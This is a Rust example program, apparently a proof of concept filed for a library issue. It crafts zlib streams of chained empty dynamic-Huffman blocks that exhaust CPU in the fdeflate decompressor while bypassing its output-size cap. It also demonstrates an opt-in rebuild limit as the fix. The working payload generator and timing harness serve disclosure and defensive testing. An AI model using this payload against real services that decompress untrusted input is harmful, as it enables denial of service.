//! Fresh PoC for issue #83, re-derived directly from the CURRENT (post-PR#73)
//! `src/decompress.rs` / `src/huffman.rs` source rather than reused from the
//! old (now-stale) PR #84 branch.
//!
//! Claim under test: every dynamic-Huffman (`BTYPE=10`) block, no matter how
//! few symbols it actually encodes or how many output bytes it produces,
//! forces `Decompressor::read_code_lengths` to call
//! `CompressedBlock::build_tables` -> `huffman::build_table`, which walks the
//! *entire* primary literal/length table (`DEFAULT_LITLEN_TABLE_SIZE` = 4096
//! entries, see src/decompress.rs) via a `for length in 1..=primary_table_bits`
//! doubling loop (src/huffman.rs), regardless of how many symbols have a
//! nonzero code length. A chain of minimal, EOB-only dynamic blocks therefore
//! costs CPU proportional to block count while producing zero output bytes,
//! so `decompress_to_vec_bounded`'s output-size cap never engages.
//!
//! Block construction (re-derived independently against current code, not
//! copy-pasted from the old PoC):
//!
//! - lit/len alphabet: exactly two length-1 codes -- symbol 0 (a filler,
//!   canonically assigned codeword 0) and symbol 256 = EOB (canonically
//!   assigned codeword 1). This is the *minimum* legal lit/len tree: the
//!   `huffman::build_table` completeness check
//!   (`codespace_used != 1 << max_length`) rejects a single length-1 symbol,
//!   so two are required to fill the length-1 codespace.
//! - distance alphabet: empty (hdist = 1, transmitted length 0), which
//!   `CompressedBlock::build_tables` special-cases into a plain `fill(0)`.
//! - code-length alphabet (used to transmit the lit/len + dist lengths):
//!   same two-symbol trick, CL-symbols 0 and 1, both length 1, canonically
//!   codewords 0 and 1 respectively -- so lengths can be written as raw bits
//!   directly without a lookup table.
//!
//! Run with: `cargo run --release --example poc_huffman_rebuild_dos`

use std::time::Instant;

/// LSB-first bit writer, matching DEFLATE's bit packing order (and this
/// crate's own `BitBuffer`, which fills a little-endian `u64` and peels bits
/// off the low end).
struct LsbBitWriter {
    out: Vec<u8>,
    acc: u32,
    acc_bits: u32,
}

impl LsbBitWriter {
    fn new() -> Self {
        Self {
            out: Vec::new(),
            acc: 0,
            acc_bits: 0,
        }
    }

    fn put(&mut self, value: u32, nbits: u32) {
        debug_assert!(nbits <= 24);
        debug_assert!(value < (1u32 << nbits));
        self.acc |= value << self.acc_bits;
        self.acc_bits += nbits;
        while self.acc_bits >= 8 {
            self.out.push(self.acc as u8);
            self.acc >>= 8;
            self.acc_bits -= 8;
        }
    }

    fn put1(&mut self, bit: u32) {
        self.put(bit, 1);
    }

    fn finish(mut self) -> Vec<u8> {
        if self.acc_bits > 0 {
            self.out.push(self.acc as u8);
        }
        self.out
    }
}

/// The order in which code-length-code-lengths are transmitted in a dynamic
/// block header (RFC 1951 section 3.2.7), copied here only as the fixed
/// wire-format constant it is (identical to `tables::CLCL_ORDER` in the
/// crate, but this file intentionally doesn't depend on crate internals so
/// it stays honest about only using the public API).
const CLCL_ORDER: [u32; 19] = [
    16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1, 15,
];

/// Emit one minimal dynamic-Huffman block that decodes to zero output bytes.
fn emit_minimal_dynamic_block(w: &mut LsbBitWriter, is_final: bool) {
    // BFINAL, then BTYPE's two bits low-bit-first (BTYPE=0b10 -> low bit 0,
    // high bit 1), matching how `Decompressor::read_block_header` recovers
    // `start >> 1 == 0b10` from `peek_bits(3)`.
    w.put1(is_final as u32);
    w.put1(0);
    w.put1(1);

    // HLIT = 257 -> field value 0 (5 bits): all 257 lit/len symbols (0..=256)
    // get an explicit code length.
    w.put(0, 5);
    // HDIST = 1 -> field value 0 (5 bits): a single (unused/empty) distance
    // symbol.
    w.put(0, 5);
    // HCLEN = 19 -> field value 15 (4 bits): transmit all 19 CL lengths so
    // CL-symbol 1 (late in CLCL_ORDER) is available.
    w.put(15, 4);

    // CL-alphabet: symbols 0 and 1 both get length 1 (everything else is
    // absent / length 0), which is the minimum *complete* code the
    // `is_distance_table=false` path in `huffman::build_table` will accept.
    for &sym in CLCL_ORDER.iter() {
        let len = if sym == 0 || sym == 1 { 1 } else { 0 };
        w.put(len, 3);
    }

    // Now transmit the 258 (hlit + hdist) code-length values themselves,
    // each coded with the 2-symbol CL tree above. By the canonical
    // (ascending-symbol-index-within-length) codeword assignment that
    // `huffman::build_table` performs, CL-symbol 0 -> codeword "0" and
    // CL-symbol 1 -> codeword "1", one bit each -- so we can write the
    // sequence directly:
    //   lit/len symbol 0   (filler)      -> code length 1
    //   lit/len symbols 1..=255          -> code length 0 (absent)
    //   lit/len symbol 256 (EOB)         -> code length 1
    //   dist symbol 0                    -> code length 0 (absent/empty)
    w.put1(1);
    for _ in 0..255 {
        w.put1(0);
    }
    w.put1(1); // EOB has a length
    w.put1(0); // the lone distance slot stays empty

    // Compressed data: by the same canonical assignment applied to the
    // lit/len tree (symbol 0 -> codeword 0, symbol 256/EOB -> codeword 1),
    // a single "1" bit ends the block immediately with zero output bytes.
    w.put1(1);
}

/// Build a full zlib stream (2-byte header + `n` chained minimal dynamic
/// blocks + 4-byte big-endian Adler-32 trailer) that decodes to zero bytes.
fn build_payload(n: usize) -> Vec<u8> {
    let mut w = LsbBitWriter::new();
    for i in 0..n {
        emit_minimal_dynamic_block(&mut w, i + 1 == n);
    }
    let body = w.finish();

    let mut stream = Vec::with_capacity(body.len() + 6);
    stream.push(0x78); // CMF: deflate, 32K window
    stream.push(0x9c); // FLG: default compression, no dict, checked to be a multiple of 31
    stream.extend_from_slice(&body);
    stream.extend_from_slice(&1u32.to_be_bytes()); // Adler-32 of the empty string is 1
    stream
}

fn main() {
    // Correctness gate: confirm current `main` actually accepts this
    // hand-crafted stream and decodes it to empty output before trusting
    // any timing numbers built on top of it.
    for n in [1usize, 2, 3, 25] {
        let payload = build_payload(n);
        match fdeflate::decompress_to_vec(&payload) {
            Ok(out) if out.is_empty() => {}
            Ok(out) => panic!("n={n}: expected empty output, got {} bytes", out.len()),
            Err(e) => panic!("n={n}: PoC stream rejected: {e:?}"),
        }
    }
    println!("Correctness check passed on current main: n in {{1,2,3,25}} minimal dynamic blocks each decode to 0 output bytes.\n");

    println!(
        "{:>10}  {:>12}  {:>12}  {:>14}",
        "N blocks", "input bytes", "elapsed", "ns/block"
    );
    for &n in &[1_000usize, 10_000, 100_000, 1_000_000] {
        let payload = build_payload(n);
        let input_len = payload.len();

        let start = Instant::now();
        let out = fdeflate::decompress_to_vec(&payload).expect("decompression should succeed");
        let elapsed = start.elapsed();
        assert!(out.is_empty());

        println!(
            "{:>10}  {:>12}  {:>12.3?}  {:>11.1} ns",
            n,
            input_len,
            elapsed,
            elapsed.as_nanos() as f64 / n as f64
        );
    }

    // Show that decompress_to_vec_bounded's output-size cap gives no
    // protection: output is 0 bytes throughout, so even maxlen=0 never
    // engages before the full block chain has been paid for.
    println!("\ndecompress_to_vec_bounded gives no protection (output is always 0 bytes):");
    let n = 200_000usize;
    let payload = build_payload(n);
    for &maxlen in &[0usize, 1, 1024] {
        let start = Instant::now();
        let result = fdeflate::decompress_to_vec_bounded(&payload, maxlen);
        let elapsed = start.elapsed();
        let empty_ok = matches!(result, Ok(ref v) if v.is_empty());
        println!(
            "  N={n:>7} blocks, maxlen={maxlen:<6} -> ok(empty)={empty_ok:<5} elapsed={elapsed:?}"
        );
    }

    // Fix demonstration: with an opt-in `set_max_huffman_table_rebuilds`
    // budget configured, the same 1,000,000-block payload is rejected
    // almost immediately instead of paying the full linear-in-block-count
    // cost -- and the default (no budget set) is unaffected, so this is
    // opt-in only.
    println!("\nWith Decompressor::set_max_huffman_table_rebuilds(100) configured:");
    let n = 1_000_000usize;
    let payload = build_payload(n);
    let start = Instant::now();
    let mut decoder = fdeflate::Decompressor::new();
    decoder.set_max_huffman_table_rebuilds(100);
    let mut out = vec![0u8; 1024];
    let result = decoder.read(&payload, &mut out, 0);
    let elapsed = start.elapsed();
    println!(
        "  N={n:>7} blocks -> {:?}, elapsed={elapsed:?}",
        result.as_ref().map(|_| ()).map_err(|e| format!("{e:?}"))
    );
    assert!(matches!(
        result,
        Err(fdeflate::DecompressionError::HuffmanTableRebuildLimitExceeded)
    ));
}
